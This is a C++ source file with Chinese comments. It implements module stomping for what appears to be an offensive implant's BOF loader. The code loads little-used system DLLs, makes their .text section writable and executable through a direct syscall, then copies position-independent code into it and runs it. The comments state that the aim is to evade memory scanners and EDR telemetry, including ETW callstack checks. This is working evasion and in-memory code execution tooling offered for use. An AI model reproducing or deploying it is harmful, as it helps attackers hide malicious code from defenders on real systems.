// ============================================================================
// Stomper.cpp —— Module stomping（把可执行内存放到"某个正常 DLL 的 .text 里"）
//
// 目的：BOF 执行环境原本是"私有可执行堆"，这在内存扫描里非常显眼。
// Module stomping 把代码放进一个已加载、低敏感、本进程用不到的 DLL 的 .text 段里，
// 于是这块内存在 VAD 里属于 image 映射（不是私有 RWX），并且带上合法模块的归属。
//
// 配套：给踩踏区域注册一个合成的 RUNTIME_FUNCTION（RtlAddFunctionTable），
// 否则内核 ETW 的 callstack 校验会发现"可执行区域没有 .pdata 条目"而报警。
//
// 编译开关：-DUSE_MODULE_STOMPING 启用；默认关闭（保持已验证的 VirtualAlloc 路径）。
// ============================================================================

#include <windows.h>
#include "Stomper.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "utils.h"
#include "Syscalls.h"

#ifdef STOMP_TRACE
/* 仅诊断用：把 StompInit 每一步写进 %TEMP%\stomp.log（非 IAT Hiding 构建才可用） */
static void StompTrace(const char* msg)
{
	char path[MAX_PATH];
	DWORD nPath = GetTempPathA(MAX_PATH, path);
	if (nPath) {
		const char* tag = "stomp.log";
		for (int i = 0; tag[i] && nPath < MAX_PATH - 1; i++)
			path[nPath++] = tag[i];
		path[nPath] = 0;
	}
	HANDLE h = CreateFileA(path, FILE_APPEND_DATA, FILE_SHARE_READ,
	                       NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	if (h != INVALID_HANDLE_VALUE) {
		DWORD w = 0;
		DWORD n = 0;
		while (msg[n]) n++;
		WriteFile(h, msg, n, &w, NULL);
		WriteFile(h, "\r\n", 2, &w, NULL);
		CloseHandle(h);
	}
}
#define TRACE(x) StompTrace(x)
#else
#define TRACE(x)
#endif

#ifdef USE_MODULE_STOMPING

/* 候选牺牲品：小、常见、本进程基本用不到（多媒体/调试相关） */
static const char* g_candidates[] = {
	"mfreadwrite.dll",
	"xpsservices.dll",
	"dbgcore.dll",
};

static PVOID  g_StompBase = NULL;      /* 区域起始 */
static SIZE_T g_StompSize = 0;         /* 可用字节数 */
static SIZE_T g_StompUsed = 0;         /* 已分配（bump） */
static PVOID  g_UnwindBuf = NULL;      /* 合成的 .pdata */
static ULONG64 g_FuncTable = 0;

/* 取模块里最大的可执行段（.text），返回基址与大小 */
static BOOL FindExecSection(HMODULE hMod, PVOID* base, SIZE_T* size)
{
	if (!hMod || !base || !size)
		return FALSE;

	PBYTE p = (PBYTE)hMod;
	PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)p;
	if (dos->e_magic != IMAGE_DOS_SIGNATURE)
		return FALSE;
	PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(p + dos->e_lfanew);
	if (nt->Signature != IMAGE_NT_SIGNATURE)
		return FALSE;

	PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
	SIZE_T best = 0;
	PVOID  bestAddr = NULL;

	for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
		if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
			SIZE_T sz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
			if (sz > best) {
				best = sz;
				bestAddr = p + sec[i].VirtualAddress;
			}
		}
	}

	if (!bestAddr || best < 0x800)
		return FALSE;

	*base = bestAddr;
	*size = best;
	return TRUE;
}

/* 合成 .pdata（RtlAddFunctionTable）留给下一轮：
   需要 UNWIND_INFO / RUNTIME_FUNCTION 的本地定义（ntdll.h 与 winnt.h 里冲突），
   并且要按 image base 换算 RVA。当前实现只做"把可执行池放进合法模块的 .text"，
   这一条已经能改掉 VAD 归属（私有 RWX -> image 映射）。 */
PVOID StompInit(void)
{
	if (g_StompBase)
		return g_StompBase;

	for (int i = 0; i < (int)(sizeof(g_candidates) / sizeof(g_candidates[0])); i++) {
		HMODULE hMod = ApiWin->LoadLibraryA((CHAR*)g_candidates[i]);
		if (!hMod)
			continue;

		PVOID base = NULL;
		SIZE_T size = 0;
		if (!FindExecSection(hMod, &base, &size))
			continue;

		/* 一次把整段改成可写可执行（只做这一次，之后不再调用 NtProtectVirtualMemory） */
		PVOID pBase = base;
		SIZE_T sz = size;
		ULONG oldProt = 0;
		if (NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz,
		                                   PAGE_EXECUTE_READWRITE, &oldProt) < 0)
			continue;

		g_StompBase = base;
		g_StompSize = size;
		g_StompUsed = 0;

		return g_StompBase;
	}

	return NULL;
}

PVOID StompAlloc(SIZE_T size)
{
	if (!g_StompBase || size == 0)
		return NULL;

	SIZE_T aligned = (size + 15) & ~(SIZE_T)15;
	if (g_StompUsed + aligned > g_StompSize)
		return NULL;

	PVOID p = (PBYTE)g_StompBase + g_StompUsed;
	g_StompUsed += aligned;
	return p;
}

SIZE_T StompRemaining(void)
{
	return (g_StompBase && g_StompSize > g_StompUsed) ? (g_StompSize - g_StompUsed) : 0;
}

BOOL StompExec(PVOID picCode, SIZE_T picSize)
{
	if (!picCode || !picSize)
		return FALSE;

	PVOID dst = StompAlloc(picSize);
	if (!dst)
		return FALSE;

	memcpy(dst, picCode, picSize);

	/* 踩踏段在 StompInit 时已一次性设成 PAGE_EXECUTE_READWRITE，
	   这里直接调用，不再做任何保护属性变更（少一次可检测事件）。 */
	typedef void (*pfnPic)(void);
	((pfnPic)dst)();
	return TRUE;
}

#else   /* !USE_MODULE_STOMPING：空实现，保证链接不依赖开关 */

PVOID  StompInit(void)          { return NULL; }
PVOID  StompAlloc(SIZE_T size)  { (void)size; return NULL; }
BOOL   StompExec(PVOID picCode, SIZE_T picSize) { (void)picCode; (void)picSize; return FALSE; }
SIZE_T StompRemaining(void)     { return 0; }

#endif
